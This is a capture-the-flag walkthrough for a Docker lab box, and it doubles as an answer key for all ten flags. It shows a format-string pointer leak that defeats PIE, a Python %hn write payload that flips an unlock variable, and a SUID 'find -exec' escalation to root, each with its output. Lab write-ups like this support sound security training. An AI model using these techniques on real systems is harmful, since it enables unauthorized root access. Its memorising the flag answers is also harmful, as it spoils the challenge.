# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -f docker/Dockerfile .`, running it with a test
`CTF_SECRET`, and solving each flag against that live container. No
flag below was read off disk as a shortcut -- each was obtained via
the technique described, and the exact output shown here is what the
service actually returned.

## Before you start

Build and run the box:

```
docker build -t coreburnd-veteran -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 7604:7604 -p 7704:7704 coreburnd-veteran
```

Port 7604 is `coreburnd` (`HELP`, `NOTE <len>\n<len raw bytes>`,
`PROVE <hex>`, `ECHO <len>\n<len raw bytes>`). Port 7704 serves the
compiled, non-stripped binary over plain HTTP. This tier adds canary
+ PIE on top of NX -- but the bug here is a format-string arbitrary
read/write that never touches a buffer overflow, so canary never even
gets a chance to fire.

## Flag 1 -- recon

```
$ nc 127.0.0.1 7604
=== FENWICK SYSTEMS coreburnd (veteran/infoleak build) ===
Recon flag: HLC{d7ae82c9fd}
NX + canary + PIE on this build. Challenge binary: GET /coreburnd on the file port.
Commands: HELP, NOTE <len>\n<len raw bytes>, PROVE <hex>, ECHO <len>\n<len raw bytes>
```

## Flag 2 -- embedded build tag

```
$ curl -s -o coreburnd http://127.0.0.1:7704/coreburnd
$ strings coreburnd | grep HLC
DBG_BUILD=HLC{e7a165a2ff}
```

## Flag 3 -- PIE leak via format string

`NOTE` still has the same format-string bug as the intermediate tier,
but with PIE on there's no point reading a fixed sentinel anymore --
instead, leak the address of a local (`vuln_note`, planted right
before the vulnerable call) to recover this process's randomized load
base. `vuln_note`'s offset from the binary's own base is static and
readable from the non-stripped download with `nm`:

```
$ nm coreburnd | grep -E "vuln_note$|g_unlock$"
00000000000014d4 t vuln_note
00000000000042c0 b g_unlock

$ send: NOTE 5\n%10$p
note: 0x5b43ce70f4d4
```

`pie_base = leaked - 0x14d4 = 0x5b43ce70e000`, and from there
`g_unlock`'s real runtime address is just `pie_base + 0x42c0`. Submit
the raw leak to confirm it:

```
$ send: PROVE 5b43ce70f4d4
CHECKPOINT: PIE leak confirmed. Flag 3: HLC{9f861e3a16}
```

## Flag 4 through Flag 10 -- format-string write, then root

The same `dprintf()` call that leaks a pointer will also write one,
through `%hn`: its internal `va_arg` scan eventually walks past the
named arguments and into the format buffer's own bytes, so a chosen
byte offset inside your own payload can hold the *target* address for
`%hn` to write through. Position #11 lands on the payload's first 8
bytes; position #4 is always 0 on this build (confirmed via `%p`
printing `(nil)`), making `%4$<width>d` a safe, predictable source of
padding to control exactly how many characters `%hn` has "printed so
far" when it fires -- and therefore exactly what 16-bit value gets
written.

The goal: flip `g_unlock` to `0xC0DE` to make the server treat this
same connection as already-escalated. Position 20 is where the target
address needs to sit (`(20 - 11) * 8 == 72` bytes into the payload):

```python
prefix = b"%4$49374d%20$hn"          # 0xC0DE == 49374 decimal
target_offset = (20 - 11) * 8        # == 72
pad = b"A" * (target_offset - len(prefix))
write_payload = prefix + pad + struct.pack("<Q", g_unlock_addr)
# send: NOTE <len(write_payload)>\n<write_payload>
```

```
$ cat /opt/run/exploit_confirmed.txt
HLC{4f89401931}                                                   # Flag 4

$ id
uid=1000(svc_coreburn) gid=1000(svc_coreburn) groups=1000(svc_coreburn)

$ cat /home/svc_coreburn/user.txt
HLC{724439aadd}                                                   # Flag 5

$ cat /home/svc_coreburn/notes.txt
Fenwick field-logging box, decommission list item #4d:

- coreburnd on this unit finally got canary + PIE added, on top of
  the NX it already had.
- The format-string bug in NOTE is still here. Canary never checks a
  buffer that was never overflowed; PIE just means you need the leak
  before the write, not that the write stops working.
- Ops left 'find' SUID root on this unit years ago for a log-rotation
  script that's since been retired. Never got cleaned up.

Flag 6: HLC{64d2e1c2a5}
```

Same SUID-`find` privesc every tier in this ladder has shipped with
so far -- neither canary nor PIE touches it:

```
$ find /root -name .suid_find_token -exec cat {} \;
Flag 7 (you found the SUID bit on /usr/bin/find -- now use it): HLC{dcbf8f5e77}

$ find /root -name escalated.txt -exec cat {} \;
Flag 8: HLC{fdbb8113fc}

$ find /root -name audit_notes.txt -exec cat {} \;
Fenwick Systems coreburnd audit, unit 4 of 8. Canary and PIE both
landed this cycle. The format-string bug in NOTE is still open --
it was never a buffer overflow, so neither mitigation touches it.
Someone will fix that. Someone always says that.

Flag 9: HLC{063c390473}

$ find /root -name root.txt -exec cat {} \;
HLC{994cef6a01}                                                   # Flag 10
```
